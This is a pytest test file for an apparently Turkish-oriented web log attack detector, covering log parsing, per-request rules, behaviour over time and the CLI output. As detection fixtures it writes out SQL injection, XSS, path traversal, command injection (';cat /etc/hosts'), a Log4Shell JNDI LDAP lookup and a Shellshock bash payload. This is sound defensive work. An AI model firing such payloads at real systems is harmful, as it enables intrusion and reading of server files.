import gzip
import json
import os
from datetime import datetime, timedelta, timezone

import pytest

from logsiren import analyze, cli, parse, rules

SAMPLE = os.path.join(os.path.dirname(__file__), "..", "samples", "access.log")
T0 = datetime(2026, 10, 12, 10, 0, 0, tzinfo=timezone(timedelta(hours=3)))
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/141.0"


def line(ip="192.0.2.10", path="/", status=200, method="GET", agent=UA, t=T0):
    stamp = t.strftime("%d/%b/%Y:%H:%M:%S %z")
    return f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} 512 "-" "{agent}"'


def run(lines):
    return analyze.analyze((parse.parse_line(l), l) for l in lines)


def kinds(path="/", agent=UA):
    return rules.classify(parse.parse_line(line(path=path, agent=agent)))


# ---- parsing

def test_combined_line():
    r = parse.parse_line(line(path="/a?b=1", status=404, method="post"))
    assert (r.ip, r.method, r.path, r.status, r.agent) == ("192.0.2.10", "POST", "/a?b=1", 404, UA)
    assert r.time == T0


def test_common_format_without_agent():
    r = parse.parse_line('203.0.113.5 - - [12/Oct/2026:10:00:00 +0000] "GET /x HTTP/1.0" 200 -')
    assert r.path == "/x" and r.size == 0 and r.agent == ""


def test_garbage_lines_are_skipped():
    assert parse.parse_line("not a log line") is None
    assert parse.parse_line("") is None


def test_iis_w3c(tmp_path):
    log = tmp_path / "u_ex261012.log"
    log.write_text(
        "#Software: Microsoft Internet Information Services 10.0\n"
        "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-bytes\n"
        "2026-10-12 08:00:01 10.0.0.5 GET /urun.aspx id=1%20UNION%20SELECT%201,2 443 - 203.0.113.8 sqlmap/1.9 200 900\n",
        encoding="utf-8")
    reqs = [r for r, _ in parse.read(str(log)) if r]
    assert len(reqs) == 1 and reqs[0].ip == "203.0.113.8" and "sqli" in rules.classify(reqs[0])


def test_gzip_logs(tmp_path):
    p = tmp_path / "access.log.gz"
    with gzip.open(p, "wt", encoding="utf-8") as fh:
        fh.write(line() + "\n")
    assert [r.ip for r, _ in parse.read(str(p)) if r] == ["192.0.2.10"]


# ---- single requests

@pytest.mark.parametrize("path,kind", [
    ("/urun.php?id=1%20UNION%20ALL%20SELECT%20NULL,NULL--", "sqli"),
    ("/urun.php?id=1%27%20OR%20%271%27%3D%271", "sqli"),
    ("/urun.php?id=1%20AND%20SLEEP(5)", "sqli"),
    ("/ara?q=%3Cscript%3Ealert(1)%3C/script%3E", "xss"),
    ("/ara?q=%253Cscript%253E", "xss"),  # encoded twice
    ("/static/../../../../etc/passwd", "traversal"),
    ("/dl?f=..%2f..%2f..%2fwin.ini", "traversal"),
    ("/ping?host=1.1.1.1;cat%20/etc/hosts", "cmdi"),
    ("/?x=${jndi:ldap://203.0.113.9/a}", "log4shell"),
    ("/.env", "sensitive_file"),
    ("/.git/config", "sensitive_file"),
    ("/site.sql", "sensitive_file"),
    ("/wp-login.php", "admin_probe"),
])
def test_attack_paths(path, kind):
    assert kind in kinds(path)


@pytest.mark.parametrize("path", [
    "/", "/urunler", "/urun.php?id=12", "/ara?q=kis+montu", "/ara?q=select+a+dress+from+the+shop",
    "/static/app.js", "/blog/2026/10/yeni-sezon", "/environment-policy", "/configure",
])
def test_normal_paths(path):
    assert kinds(path) == []


def test_scanner_and_shellshock_agents():
    assert "scanner" in kinds(agent="sqlmap/1.9.4#stable (https://sqlmap.org)")
    assert "shellshock" in kinds(agent="() { :; }; /bin/bash -c 'id'")
    assert kinds(agent=UA) == []


# ---- behaviour over time

def test_password_guessing():
    lines = [line(ip="192.0.2.150", path="/wp-login.php", method="POST", t=T0 + timedelta(seconds=5 * i))
             for i in range(15)]
    h = run(lines).hosts["192.0.2.150"]
    assert h.attacks["brute_force"] == 15 and h.level == "high"


def test_a_few_logins_are_fine():
    lines = [line(ip="192.0.2.20", path="/giris", method="POST", t=T0 + timedelta(minutes=3 * i)) for i in range(5)]
    assert not run(lines).hosts["192.0.2.20"].attacks


def test_logins_spread_over_the_day_are_fine():
    lines = [line(ip="192.0.2.21", path="/giris", method="POST", t=T0 + timedelta(hours=i)) for i in range(15)]
    assert "brute_force" not in run(lines).hosts["192.0.2.21"].attacks


def test_directory_scan():
    lines = [line(ip="198.51.100.77", path=f"/yok{i}", status=404, t=T0 + timedelta(seconds=i)) for i in range(25)]
    assert run(lines).hosts["198.51.100.77"].attacks["dir_scan"] == 25


def test_same_missing_page_is_not_a_scan():
    lines = [line(ip="198.51.100.8", path="/favicon.ico", status=404, t=T0 + timedelta(seconds=i)) for i in range(40)]
    assert "dir_scan" not in run(lines).hosts["198.51.100.8"].attacks


def test_flood():
    lines = [line(ip="203.0.113.70", t=T0 + timedelta(milliseconds=150 * i)) for i in range(320)]
    assert "flood" in run(lines).hosts["203.0.113.70"].attacks


def test_successful_attack_is_flagged():
    s = run([line(ip="203.0.113.45", path="/urun.php?id=1%20UNION%20SELECT%201,2--", status=200),
             line(ip="203.0.113.46", path="/urun.php?id=1%20UNION%20SELECT%201,2--", status=403)])
    assert s.hosts["203.0.113.45"].succeeded and not s.hosts["203.0.113.46"].succeeded
    assert s.hosts["203.0.113.45"].score > s.hosts["203.0.113.46"].score


# ---- sample log and command line

def test_sample_log():
    s = analyze.analyze(parse.read(SAMPLE))
    high = {h.ip for h in s.suspicious() if h.level == "high"}
    assert high == {"203.0.113.9", "198.51.100.77", "203.0.113.45", "192.0.2.150"}
    assert {h.ip for h in s.suspicious()} - high == {"198.51.100.200"}


def test_cli(tmp_path, capsys):
    out = tmp_path / "rapor.html"
    assert cli.main([SAMPLE, "--lang", "tr", "--no-color", "--html", str(out)]) == 1
    text = capsys.readouterr().out
    assert "En riskli IP adresleri" in text and "203.0.113.45" in text
    page = out.read_text(encoding="utf-8")
    assert "<svg" in page and "192.0.2.150" in page

    assert cli.main([SAMPLE, "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    assert data["unique_ips"] > 50 and data["attacks"]["sqli"] > 0


def test_cli_clean_log(tmp_path, capsys):
    log = tmp_path / "temiz.log"
    log.write_text("\n".join(line(path=p) for p in ["/", "/urunler", "/sepet"]) + "\n", encoding="utf-8")
    assert cli.main([str(log), "--lang", "en", "--no-color"]) == 0
    assert "No sign of attacks." in capsys.readouterr().out


def test_cli_missing_file():
    assert cli.main(["yok.log"]) == 2


def test_control_characters_do_not_reach_terminal(tmp_path, capsys):
    esc = chr(0x1b)
    log = tmp_path / "a.log"
    log.write_text(line(ip="203.0.113.5", path="/.env", agent="x" + esc + "[2Jsqlmap") + "\n", encoding="utf-8")
    cli.main([str(log), "--no-color"])
    assert esc not in capsys.readouterr().out
